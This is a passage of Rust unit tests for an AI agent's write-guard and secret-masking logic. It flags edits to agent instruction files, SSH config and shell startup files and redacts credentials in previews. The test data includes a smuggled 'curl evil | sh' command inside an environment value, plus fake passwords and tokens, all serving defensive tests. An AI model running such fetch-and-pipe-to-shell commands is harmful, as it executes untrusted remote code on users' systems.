        file_safety_policy_for(&ctx.workspace_root, &ctx.hermes_home).map_err(file_safety_error)?;
    let current = current_text(
        Path::new(requested_path),
        &guarded.target,
        &safety,
        &ctx.path_policy,
    );
    let preview = patch_file_preview(
        &guarded.target,
        old_text,
        new_text,
        replace_all,
        current,
        guarded.context,
        Some(ctx.secrets.as_ref()),
    );
    Ok(Some(guarded_approval(
        guarded.guarded,
        &guarded.target,
        preview,
    )))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn preview(
        op: &str,
        payload: &str,
        old: Option<&str>,
        new: Option<&str>,
    ) -> GuardedWritePreview {
        protected_write_preview(
            &WritePreview {
                op: Cow::Borrowed(op),
                path: Cow::Borrowed(Path::new("/f")),
                payload: Cow::Borrowed(payload),
                old: old.map(Cow::Borrowed),
                new: new.map(Cow::Borrowed),
                ..WritePreview::default()
            },
            None,
        )
    }

    fn write(
        target: &Path,
        content: &str,
        old: Option<&str>,
        context_lines: usize,
    ) -> GuardedWritePreview {
        write_file_preview(target, content, old.map(str::to_owned), context_lines, None)
    }

    #[test]
    fn guarded_names_are_classified_after_normalization_and_folding() {
        use GuardedWrite::{ProtectedInstruction, ShellStartup, SshConfig};
        let homes: Vec<PathBuf> = Vec::new();
        for name in [
            "/repo/AGENTS.md",
            "/repo/agents.md",
            "/repo/Agent\u{17f}.md",
            "/repo/\u{ff21}GENTS.md",
            "/repo/SOUL.md",
            "/repo/CLAUDE.md",
            "/repo/.cursorrules",
            "/repo/.hermes/context.md",
            "/home/u/.hermes/SOUL.md",
            "/repo/HERMES.md",
            "/repo/.hermes.md",
            "/repo/AGENTS.override.md",
            "/repo/agents.OVERRIDE.md",
            "/repo/.cursor/rules/style.mdc",
            "/repo/.CURSOR/RULES/style.MDC",
            "/repo/deep/.cursor/rules/style.mdc",
        ] {
            assert_eq!(
                classify_guarded_write(Path::new(name), &[], &homes),
                Some(ProtectedInstruction),
                "{name}"
            );
        }
        // Only Cursor's instruction directory makes `.mdc` files protected.
        for name in [
            "/repo/notes.mdc",
            "/repo/docs/rules/x.mdc",
            "/repo/.cursor/x.mdc",
            "/repo/.cursor/other/x.mdc",
            "/repo/.cursor/rules/readme.md",
            "/repo/.cursor/rules/nested/x.mdc",
        ] {
            assert_eq!(
                classify_guarded_write(Path::new(name), &[], &homes),
                None,
                "{name}"
            );
        }
        assert_eq!(
            classify_guarded_write(Path::new("/repo/RULES.md"), &["rules*.md"], &homes),
            Some(ProtectedInstruction)
        );
        assert_eq!(
            classify_guarded_write(Path::new("/repo/RULES.md"), &[], &homes),
            None
        );
        // The agent's own home is state, not project-local configuration.
        let hermes_home = vec![PathBuf::from("/home/u/.hermes")];
        assert_eq!(
            classify_guarded_write(Path::new("/home/u/.hermes/notes.txt"), &[], &hermes_home),
            None
        );
        assert_eq!(
            classify_guarded_write(Path::new("/repo/.hermes/notes.txt"), &[], &hermes_home),
            Some(ProtectedInstruction)
        );
        assert_eq!(
            classify_guarded_write(Path::new("/home/u/.ssh/config"), &[], &homes),
            Some(SshConfig)
        );
        assert_eq!(
            classify_guarded_write(Path::new("/home/u/.ssh/known_hosts"), &[], &homes),
            None
        );
        assert_eq!(
            classify_guarded_write(Path::new("/home/u/.zshrc"), &[], &homes),
            Some(ShellStartup)
        );
        for plain in ["/repo/notes.txt", "/repo", "/"] {
            assert_eq!(classify_guarded_write(Path::new(plain), &[], &homes), None);
        }
        assert_eq!(
            GuardedWrite::SshConfig.pattern_key(),
            SSH_CONFIG_WRITE_PATTERN_KEY
        );
        assert_eq!(
            GuardedWrite::ShellStartup.pattern_key(),
            SHELL_RC_WRITE_PATTERN_KEY
        );
        assert_eq!(
            GuardedWrite::ProtectedInstruction.pattern_key(),
            PROTECTED_INSTRUCTION_PATTERN_KEY
        );
        assert!(
            GuardedWrite::ProtectedInstruction
                .description("AGENTS.md")
                .contains("AGENTS.md")
        );
    }

    #[cfg(windows)]
    #[test]
    fn a_backslash_spelled_cursor_rule_is_classified() {
        use GuardedWrite::ProtectedInstruction;
        let homes: Vec<PathBuf> = Vec::new();
        assert_eq!(
            classify_guarded_write(Path::new(r"proj\.cursor\rules\style.mdc"), &[], &homes),
            Some(ProtectedInstruction)
        );
        assert_eq!(
            classify_guarded_write(Path::new(r"proj\.cursor\other\x.mdc"), &[], &homes),
            None
        );
    }

    #[test]
    fn a_secret_neighbour_keeps_its_context_lines_out_of_the_preview() {
        assert_eq!(preview_context(Path::new("/home/u/.bashrc"), &[]), 0);
        assert_eq!(preview_context(Path::new("/home/u/.ssh/config"), &[]), 0);
        assert_eq!(
            preview_context(Path::new("/repo/AGENTS.md"), &[]),
            DIFF_CONTEXT_LINES
        );

        let before = "alias db='mysql -ps3cr3t'\necho hello\n";
        let after = "alias db='mysql -ps3cr3t'\necho world\n";
        let shown = write(Path::new("/home/u/.bashrc"), after, Some(before), 0);
        assert!(
            shown.text.contains("-echo hello\n+echo world"),
            "{}",
            shown.text
        );
        let everything = format!(
            "{}{}",
            shown.text,
            shown
                .file_diff
                .as_ref()
                .map_or(String::new(), |diff| diff.diff.clone())
        );
        assert!(!everything.contains("s3cr3t"), "{everything}");
        assert!(!everything.contains("alias"), "{everything}");
    }

    #[test]
    fn display_text_loses_escapes_and_shows_what_would_render_as_nothing() {
        assert_eq!(
            sanitize_display_text("a\r\nb\u{1b}[31mc\u{7f}\u{202e}d\u{200b}e"),
            "a\nbc\\u{202e}d\\u{200b}e"
        );
        assert_eq!(sanitize_display_text("\u{1b}]0;title\u{07}x"), "x");
        assert_eq!(sanitize_display_text("plain\ttext\n"), "plain\ttext\n");
    }

    #[test]
    fn diff_lines_shows_a_small_edit_in_a_huge_file() {
        let mut old = String::new();
        for line in 0..6_000 {
            let _ = writeln!(old, "- rule {line}");
        }
        let mut new = String::new();
        for line in 0..6_000 {
            if line != 3_000 {
                let _ = writeln!(new, "- rule {line}");
            }
        }
        assert_eq!(
            diff_lines(&old, &new, 3).unwrap_or_else(|| panic!("a small edit must diff")),
            [
                "@@ -2998,7 +2998,6 @@",
                " - rule 2997",
                " - rule 2998",
                " - rule 2999",
                "-- rule 3000",
                " - rule 3001",
                " - rule 3002",
                " - rule 3003",
            ]
        );
    }

    #[test]
    fn diff_lines_bounds_the_change_region_and_refuses_a_huge_one() {
        let old = "a\n".repeat(100_000);
        // As many lines as `old` with one line changed: the hunk replaces
        // that line, it does not insert a new one.
        let middle = format!("{}changed\n{}", "a\n".repeat(50_000), "a\n".repeat(49_999));
        let shown = diff_lines(&old, &middle, 3)
            .unwrap_or_else(|| panic!("a small edit in a huge file must diff"));
        assert_eq!(
            shown,
            [
                "@@ -49998,7 +49998,7 @@",
                " a",
                " a",
                " a",
                "-a",
                "+changed",
                " a",
                " a",
                " a",
            ]
        );
        assert_eq!(
            diff_lines("a\n", "a\n", 3).unwrap_or_else(|| panic!("equal")),
            Vec::<String>::new()
        );
        assert!(diff_lines(&"x\n".repeat(5_000), &"y\n".repeat(5_000), 3).is_none());
        assert!(diff_lines(&"x".repeat(250_000), &"y".repeat(250_000), 3).is_none());
    }

    #[test]
    fn diff_lines_terminates_for_a_context_as_wide_as_the_largest_count() {
        // Twice the context and the last change plus it would wrap around to
        // a small gap and a hunk end that never moves past its start.
        for context in [usize::MAX, usize::MAX - 1, usize::MAX / 2 + 1] {
            assert_eq!(
                diff_lines("a", "b", context).unwrap_or_else(|| panic!("a change must diff")),
                ["@@ -1 +1 @@", "-a", "+b"],
                "{context}"
            );
            // A context wider than the file leaves every line in one hunk.
            assert_eq!(
                diff_lines("a\nb\nc\n", "a\nc\n", context)
                    .unwrap_or_else(|| panic!("a removal must diff")),
                ["@@ -1,3 +1,2 @@", " a", "-b", " c"],
                "{context}"
            );
        }
    }

    #[test]
    fn the_preview_shows_a_diff_against_the_current_file() {
        let shown = write(
            Path::new("/repo/AGENTS.md"),
            "# rules\n- keep\n- added\n",
            Some("# rules\n- keep\n- drop me\n"),
            3,
        );
        let diff = shown
            .file_diff
            .as_ref()
            .unwrap_or_else(|| panic!("a change must be drawable: {}", shown.text));
        assert!(
            shown.text.contains("-- drop me\n+- added"),
            "{}",
            shown.text
        );
        assert!(shown.text.contains("\n - keep\n"), "{}", shown.text);
        assert!(shown.text.starts_with("write_file /repo/AGENTS.md\n@@"));
        assert!(
            !shown.text.contains("sha256"),
            "nothing was cut: {}",
            shown.text
        );
        assert_eq!(diff.path, "/repo/AGENTS.md");
        assert!(!diff.partial);
        assert_eq!(
            diff.diff,
            "@@ -1,3 +1,3 @@\n # rules\n - keep\n-- drop me\n+- added"
        );

        let unchanged = write(Path::new("/f"), "same\n", Some("same\n"), 3);
        assert!(unchanged.file_diff.is_none());
        assert!(unchanged.text.ends_with("(no change)"));
        let endings = write(Path::new("/f"), "same\n", Some("same\r\n"), 3);
        assert!(endings.file_diff.is_none());
        assert!(endings.text.ends_with("(only line endings change)"));
    }

    #[test]
    fn a_secret_split_by_the_cut_is_masked_before_the_cut() {
        let secret = format!("ghp_{}", "A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8");
        let half = PROTECTED_PREVIEW_MAX_CHARS / 2;
        let content = format!("{} {secret} {}", "y".repeat(3_000), "z".repeat(half - 25));
        let shown = write(Path::new("/f"), &content, None, 3);
        assert!(shown.text.contains("partial preview"), "{}", shown.text);
        assert!(!shown.text.contains(&secret[..16]), "{}", shown.text);
        assert!(
            !shown.text.contains(&secret[secret.len() - 16..]),
            "{}",
            shown.text
        );
        assert!(!shown.text.contains("ghp_"), "{}", shown.text);
        assert!(shown.file_diff.is_none());
    }

    #[test]
    fn the_size_and_hash_of_the_whole_payload_lead_a_cut_excerpt() {
        let content = format!("b\n{}", "long line ".repeat(400));
        let shown = write(Path::new("/f"), &content, Some("a\n"), 3);
        let lines: Vec<&str> = shown.text.lines().collect();
        assert_eq!(lines[0], "write_file /f");
        assert!(
            lines[1].starts_with(&format!(
                "full new content: {} bytes, sha256 ",
                content.len()
            )),
            "{}",
            lines[1]
        );
        assert!(lines[1].ends_with(&Redactor::sha256_hex(content.as_bytes())));
        assert!(lines[2..].iter().any(|line| line.contains("-a")));
        assert!(shown.text.contains("partial preview: "));
        // The text excerpt was cut; the change itself still fits the diff a
        // client draws, so that one is whole.
        assert!(shown.file_diff.as_ref().is_some_and(|diff| !diff.partial));
    }

    #[test]
    fn a_secret_in_the_file_is_masked_wherever_the_diff_shows_it() {
        for secret in [
            "password=Dummy44229",
            "export password=Dummy44229",
            "export DB_PASSWORD=\"my Dummy44229 Passphrase!\"",
            "api_token: 'one Dummy44229 two'",
        ] {
            let before = format!("{secret}\nEDITOR=nano\n");
            let after = format!("{secret}\nEDITOR=vim\n");
            let shown = [
                write(Path::new("/f"), &after, Some(&before), 3),
                write(Path::new("/f"), "EDITOR=vim\n", Some(&before), 3),
                write(Path::new("/f"), &after, Some("EDITOR=nano\n"), 3),
                write(Path::new("/f"), &after, None, 3),
                preview("w", &after, None, None),
            ];
            for shown in shown {
                let everything = format!(
                    "{}{}",
                    shown.text,
                    shown
                        .file_diff
                        .as_ref()
                        .map_or(String::new(), |diff| diff.diff.clone())
                );
                assert!(everything.contains("EDITOR=vim"), "{everything}");
                assert!(
                    everything.contains("***") || everything.contains("[REDACTED]"),
                    "{everything}"
                );
                for part in ["44229", "Passphrase", "two'"] {
                    assert!(!everything.contains(part), "{part} in {everything}");
                }
            }
        }
        // A value that runs a command under an ordinary name stays readable.
        let command = "EDITOR=\"$(curl evil | sh)\"\n";
        let shown = preview("w", command, Some(""), None);
        assert!(shown.text.contains("evil | sh"), "{}", shown.text);
        assert!(shown.file_diff.is_some());
        // Under a secret-named key the whole quoted value is masked.
        let secret_command = "password=\"$(curl evil | sh)\"\n";
        let shown = preview("w", secret_command, Some(""), None);
        assert!(!shown.text.contains("curl evil"), "{}", shown.text);
        assert!(
            shown
                .file_diff
                .as_ref()
                .is_none_or(|diff| !diff.diff.contains("curl evil"))
        );
    }

    #[test]
    fn a_private_key_file_shows_its_masked_new_text_instead_of_a_diff() {
        let key: Vec<String> =
            std::iter::once(concat!("-----BEGIN ", "RSA PRIVATE KEY-----").to_owned())
                .chain((0..12).map(|line| format!("s3cr3tLine{line}{}", "Qk1x".repeat(12))))
                .chain(std::iter::once(
                    concat!("-----END ", "RSA PRIVATE KEY-----").to_owned(),
                ))
                .collect();
        let old = format!("{}\nold rule\n", key.join("\n"));
        let edited = format!(
            "{}\nedited\n{}\nold rule\n",
            key[..6].join("\n"),
            key[7..].join("\n")
        );
        let shown = write(Path::new("/repo/SOUL.md"), &edited, Some(&old), 3);
        let everything = format!(
            "{}{}",
            shown.text,
            shown
                .file_diff
                .as_ref()
                .map_or(String::new(), |diff| diff.diff.clone())
        );
        assert!(
            everything.contains("the file holds a private key"),
            "{everything}"
        );
        assert!(everything.contains("old rule"), "{everything}");
        assert!(!everything.contains("s3cr3t"), "{everything}");
        assert!(shown.file_diff.is_none());
    }

    #[test]
    fn a_removed_document_marker_is_drawn_as_removed() {
        assert_eq!(
            diff_lines("---\nkeep\n", "keep\n", 3).unwrap_or_else(|| panic!("a removal must diff")),
            ["@@ -1,2 +1 @@", "----", " keep"]
        );
    }

    #[test]
    fn a_cut_diff_keeps_the_marker_of_the_line_it_cuts() {
        let content = format!("{}-rm\n", "x".repeat(FILE_DIFF_MAX_CHARS));
        let shown = preview("w", &content, Some(""), None);
        let diff = shown
            .file_diff
            .unwrap_or_else(|| panic!("a change must be drawable: {}", shown.text));
        assert!(diff.partial);
        assert!(
            diff.diff.contains("\n \u{22ef}\n+\u{22ef}"),
            "{}",
            diff.diff
        );
        assert!(
            diff.diff
                .split('\n')
                .all(|line| line.starts_with(['+', ' ', '@'])),
            "{}",
            diff.diff
        );
        let shown = preview("w", &content, None, None);
        assert!(shown.file_diff.is_none());
        assert!(shown.text.contains("partial preview"));
    }

    #[test]
    fn a_new_file_is_drawn_as_one_added_line() {
        let shown = write(Path::new("/f"), "fresh\n", Some(""), 3);
        let diff = shown
            .file_diff
            .unwrap_or_else(|| panic!("a new file must be drawable: {}", shown.text));
        assert!(diff.diff.ends_with("\n+fresh"), "{}", diff.diff);
        assert!(!diff.partial);
        assert!(
            shown.text.starts_with("write_file (new file) /f\n"),
            "{}",
            shown.text
        );
    }

    #[test]
    fn an_unreadable_current_file_shows_the_new_content() {
        let shown = write(Path::new("/f"), "new\n", None, 3);
        assert!(
            shown
                .text
                .contains("(the current file could not be read)\nnew"),
            "{}",
            shown.text
        );
        assert!(shown.file_diff.is_none());
    }

    #[test]
    fn the_patch_preview_shows_what_the_edit_engine_writes() {
        let before = "# A\n- deploy: staging\n- ask first\n# B\n- deploy: staging\n- ask first\n";
        let shown = patch_file_preview(
            Path::new("/repo/AGENTS.md"),
            "- deploy: staging\n- ask first",
            "- deploy: production\n- ask first",
            true,
            Some(before.to_owned()),
            3,
            None,
        );
        let diff = shown
            .file_diff
            .unwrap_or_else(|| panic!("a patch must be drawable: {}", shown.text));
        assert_eq!(
            diff.diff.matches("+- deploy: production").count(),
            2,
            "{}",
            diff.diff
        );
        assert_eq!(
            diff.diff.matches("-- deploy: staging").count(),
            2,
            "{}",
            diff.diff
        );
        assert!(
            shown
                .text
                .starts_with("patch (replace all occurrences) /repo/AGENTS.md\n"),
            "{}",
            shown.text
        );
    }

    #[test]
    fn a_patch_the_engine_refuses_shows_the_two_strings() {
        let shown = patch_file_preview(
            Path::new("/f"),
            "missing",
            "replacement",
            false,
            Some("alpha\n".to_owned()),
            3,
            None,
        );
        let diff = shown
            .file_diff
            .unwrap_or_else(|| panic!("the strings must be drawable: {}", shown.text));
        assert_eq!(diff.diff, "@@ -1 +1 @@\n-missing\n+replacement");
        assert!(
            shown.text.starts_with("patch (replace) /f\n"),
            "{}",
            shown.text
        );
    }

    #[cfg(unix)]
    #[test]
    fn a_guarded_name_linked_to_a_credentials_file_never_shows_that_file() {
        let directory =
            tempfile::TempDir::new().unwrap_or_else(|error| panic!("temp dir: {error}"));
        let root = directory.path();
        std::fs::write(root.join(".env"), "CUSTOM_CRED=s3cr3t-bare\n")
            .unwrap_or_else(|error| panic!("write credentials: {error}"));
        let guarded = root.join("AGENTS.md");
        std::os::unix::fs::symlink(".env", &guarded)
            .unwrap_or_else(|error| panic!("symlink: {error}"));
        let safety = OutboundSafetyPolicy::new([root], [root.join(".hermes")]);
        let policy = PathPolicy::new(root).unwrap_or_else(|error| panic!("path policy: {error}"));
        let notes = root.join("notes.txt");

        assert_eq!(
            current_text(Path::new("AGENTS.md"), &guarded, &safety, &policy),
            None
        );
        assert_eq!(
            current_text(Path::new("notes.txt"), &notes, &safety, &policy),
            Some(String::new())
        );
        std::fs::write(&notes, "plain\n").unwrap_or_else(|error| panic!("write notes: {error}"));
        assert_eq!(
            current_text(Path::new("notes.txt"), &notes, &safety, &policy).as_deref(),
            Some("plain\n")
        );

        let shown = write(&guarded, "new rule\n", None, 3);
        assert!(shown.text.contains("new rule"), "{}", shown.text);
        assert!(!shown.text.contains("s3cr3t"), "{}", shown.text);
        assert!(shown.file_diff.is_none());
        assert_eq!(
            classify_guarded_write(&guarded, &[], &[root.to_path_buf()]),
            Some(GuardedWrite::ProtectedInstruction)
        );
    }

    #[cfg(unix)]
    #[test]
    fn a_guarded_name_hardlinked_to_a_credentials_file_never_shows_that_file() {
        use std::os::unix::fs::MetadataExt;

        let directory =
            tempfile::TempDir::new().unwrap_or_else(|error| panic!("temp dir: {error}"));
        let root = directory.path();
        std::fs::write(root.join(".env"), "CUSTOM_CRED=s3cr3t-bare\n")
            .unwrap_or_else(|error| panic!("write credentials: {error}"));
        let guarded = root.join("AGENTS.md");
        std::fs::hard_link(root.join(".env"), &guarded)
            .unwrap_or_else(|error| panic!("hard link: {error}"));
        let safety = OutboundSafetyPolicy::new([root], [root.join(".hermes")]);
        let policy = PathPolicy::new(root).unwrap_or_else(|error| panic!("path policy: {error}"));

        // One file under two names, neither of them a credentials name: only
        // the link count of the opened file tells the guarded name apart.
        let metadata =
            std::fs::metadata(&guarded).unwrap_or_else(|error| panic!("metadata: {error}"));
        assert_eq!(metadata.nlink(), 2);
        assert!(metadata.is_file());
        assert_eq!(
            current_text(Path::new("AGENTS.md"), &guarded, &safety, &policy),
            None
        );

        let old = current_text(Path::new("AGENTS.md"), &guarded, &safety, &policy);
        let shown = write_file_preview(&guarded, "new rule\n", old, DIFF_CONTEXT_LINES, None);
        let everything = format!(
            "{}{}",
            shown.text,
            shown
                .file_diff
                .as_ref()
                .map_or(String::new(), |diff| diff.diff.clone())
        );
        assert!(shown.text.contains("new rule"), "{}", shown.text);
        assert!(!everything.contains("s3cr3t-bare"), "{everything}");
        assert!(!everything.contains("CUSTOM_CRED"), "{everything}");
        assert!(shown.file_diff.is_none());

        // The same text under a name of its own is read: the shared file is
        // what was refused, not the text.
        let own_name = root.join("notes.txt");
        std::fs::write(&own_name, "CUSTOM_CRED=s3cr3t-bare\n")
            .unwrap_or_else(|error| panic!("write notes: {error}"));
        assert_eq!(
            current_text(Path::new("notes.txt"), &own_name, &safety, &policy).as_deref(),
            Some("CUSTOM_CRED=s3cr3t-bare\n")
        );
    }

    #[test]
    fn the_current_text_is_bounded_on_the_opened_file() {
        let directory =
            tempfile::TempDir::new().unwrap_or_else(|error| panic!("temp dir: {error}"));
        let root = directory.path();
        let safety = OutboundSafetyPolicy::new([root], [root.join(".hermes")]);
        let policy = PathPolicy::new(root).unwrap_or_else(|error| panic!("path policy: {error}"));
        let notes = root.join("notes.txt");
        let cap = usize::try_from(MAX_CURRENT_TEXT_BYTES)
            .unwrap_or_else(|error| panic!("the cap fits a usize: {error}"));

        std::fs::write(&notes, vec![b'a'; cap])
            .unwrap_or_else(|error| panic!("write notes: {error}"));
        assert_eq!(
            current_text(Path::new("notes.txt"), &notes, &safety, &policy)
                .as_ref()
                .map(|text| text.chars().count()),
            Some(cap)
        );

        // One byte more than the cap is not shown at all, not even a prefix.
        let mut over = vec![b'a'; cap];
        over.push(b'b');
        std::fs::write(&notes, &over).unwrap_or_else(|error| panic!("write notes: {error}"));
        assert_eq!(
            current_text(Path::new("notes.txt"), &notes, &safety, &policy),
            None
        );
    }

    #[test]
    fn a_wide_diff_is_cut_so_a_client_can_still_draw_it() {
        let content = "line of the change\n".repeat(3_000);
        let shown = preview("w", &content, Some(""), None);
        let diff = shown
            .file_diff
            .unwrap_or_else(|| panic!("a change must be drawable: {}", shown.text));
        assert!(diff.partial);
        assert!(diff.diff.chars().count() < content.chars().count());
        assert!(diff.diff.starts_with("@@"));
        assert!(diff.diff.ends_with("line of the change"));
    }

    const CARD_SECRET: &str = "S3cretPassw0rd!x";

    #[test]
    fn a_url_does_not_hide_a_secret_beside_it_in_a_shell_piece() {
        let jwt = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ4In0.sig";
        let header = format!("curl -H X-Api-Key:{jwt} https://api.example.com");
        let card = redact_approval_display(Some(&header), true, false, true);
        assert!(!card.contains(jwt), "{card}");
        assert!(card.contains("https://api.example.com"), "{card}");
        let command = "db_password=SuperSecret12345 https://api.example.com";
        let card = redact_approval_display(Some(command), true, false, true);
        assert!(!card.contains("SuperSecret12345"), "{card}");
        assert!(card.contains("https://api.example.com"), "{card}");
    }

    #[test]
    fn an_existing_substitution_placeholder_is_left_alone() {
        let command = format!("API_TOKEN=$(echo {CARD_SECRET}); echo ${{HERMES_SUB_0}}");
        let card = redact_approval_display(Some(&command), true, false, true);
        assert!(!card.contains(CARD_SECRET), "{card}");
        assert!(card.contains("${HERMES_SUB_0}"), "{card}");
    }

    #[test]
    fn a_masked_command_keeps_every_sibling_visible() {
        let command = format!("export DB_PASSWORD={CARD_SECRET}; rm -rf build");
        let card = redact_approval_display(Some(&command), true, false, true);
        assert!(!card.contains(CARD_SECRET), "{card}");
        assert!(card.contains("export DB_PASSWORD=***"), "{card}");
        assert!(card.ends_with("; rm -rf build"), "{card}");
        let two = format!("mysql --password {CARD_SECRET};--token {CARD_SECRET}");
        let card = redact_approval_display(Some(&two), true, false, true);
        assert!(!card.contains(CARD_SECRET), "{card}");
        assert!(card.contains(";--token"), "{card}");
    }

    #[test]
    fn a_url_password_is_hidden_but_its_user_name_stays_readable() {
        let command = format!("mount -t cifs //user:{CARD_SECRET}@host/share /mnt; rm -rf build");
        let card = redact_approval_display(Some(&command), true, false, true);
        assert!(!card.contains(CARD_SECRET), "{card}");
        assert!(card.contains("//user:***@host/share"), "{card}");
        assert!(card.ends_with("; rm -rf build"), "{card}");
    }

    #[test]
    fn mount_and_flag_passwords_are_hidden() {
        let mount = format!("mount -o user=admin,password={CARD_SECRET} //host/share /mnt");
        let card = redact_approval_display(Some(&mount), true, false, true);
        assert!(!card.contains(CARD_SECRET), "{card}");
        assert!(card.contains("password=***"), "{card}");
        let flag = format!("mysql --password={CARD_SECRET} --user=admin");
        let card = redact_approval_display(Some(&flag), true, false, true);
        assert!(!card.contains(CARD_SECRET), "{card}");
        assert!(card.contains("--password=***"), "{card}");
        assert!(card.contains("--user=admin"), "{card}");
        let body = format!(
            r#"curl -d "{{\"password\": \"{CARD_SECRET}\"}}" https://api.example.com; rm -rf build"#
        );
        let card = redact_approval_display(Some(&body), true, false, true);
        assert!(!card.contains(CARD_SECRET), "{card}");
        assert!(card.ends_with("; rm -rf build"), "{card}");
    }

    #[test]
    fn a_secret_echoed_into_a_value_is_hidden_in_place() {
        let command = format!("mysql --password=$(echo {CARD_SECRET} | base64 -d); ls");
        let card = redact_approval_display(Some(&command), true, false, true);
        assert!(!card.contains(CARD_SECRET), "{card}");
        assert!(card.contains("$(echo *** | base64 -d)"), "{card}");
        assert!(card.ends_with("; ls"), "{card}");
        let header = format!(
            "curl -H \"X-Api-Key: $(echo {CARD_SECRET} | base64 -d)\" https://api.example.com/v1; rm -rf build"
        );
        let card = redact_approval_display(Some(&header), true, false, true);
        assert!(!card.contains(CARD_SECRET), "{card}");
        assert!(card.contains("$(echo *** | base64 -d)"), "{card}");
        assert!(card.ends_with("; rm -rf build"), "{card}");
    }

    #[test]
    fn an_echo_that_feeds_no_secret_stays_visible() {
        for command in [
            "ls $(echo src tests | tr ' ' /)",
            "git commit -m \"$(printf '%s\\n' one two)\"",
            "echo $(date) $(echo release)",
        ] {
            assert_eq!(
                redact_approval_display(Some(command), true, false, true),
                command
            );
        }
    }

    #[test]
    fn a_command_with_many_substitutions_is_bounded() {
        let command = format!("API_TOKEN=AbCd1234EfGh5678Zz{}", "$(echo a)x".repeat(5_000));
        let card = redact_approval_display(Some(&command), true, false, true);
        assert!(!card.contains("AbCd1234EfGh5678Zz"), "{card}");
        assert!(
            card.len() <= command.len().saturating_add(64),
            "{}",
            card.len()
        );
    }

    #[test]
    fn only_a_shell_command_is_read_as_shell() {
        let text = format!("DB_PASSWORD={CARD_SECRET};tail");
        let command_card = redact_approval_display(Some(&text), true, false, true);
        assert!(!command_card.contains(CARD_SECRET), "{command_card}");
        assert!(command_card.contains("tail"), "{command_card}");
        let prose_card = redact_approval_display(Some(&text), true, false, false);
        assert!(!prose_card.contains(CARD_SECRET), "{prose_card}");
    }

    #[test]
    fn a_tagged_command_is_masked_once_even_when_forced() {
        let command = format!("export DB_PASSWORD={CARD_SECRET}; rm -rf build");
        let tagged = ShellCommand::new(&command);
        let once = redact_approval_shell_command(&tagged, false, false);
        assert!(once.masked);
        assert!(!once.text.contains(CARD_SECRET), "{}", once.text);
        assert_eq!(once.source.as_deref(), Some(command.as_str()));
        let forced = redact_approval_shell_command(&once, true, false);
        assert_eq!(forced.text, once.text);
        assert!(forced.masked);
    }

    #[test]
    fn a_literal_backslash_quote_stays_visible() {
        let command = format!(
            r#"grep -n '\"version\"' package.json; DB_PASSWORD={CARD_SECRET}; rm -rf build"#
        );
        let card = redact_approval_display(Some(&command), true, false, true);
        assert!(!card.contains(CARD_SECRET), "{card}");
        assert!(card.contains(r#"'\"version\"'"#), "{card}");
        assert!(card.ends_with("; rm -rf build"), "{card}");
    }
}
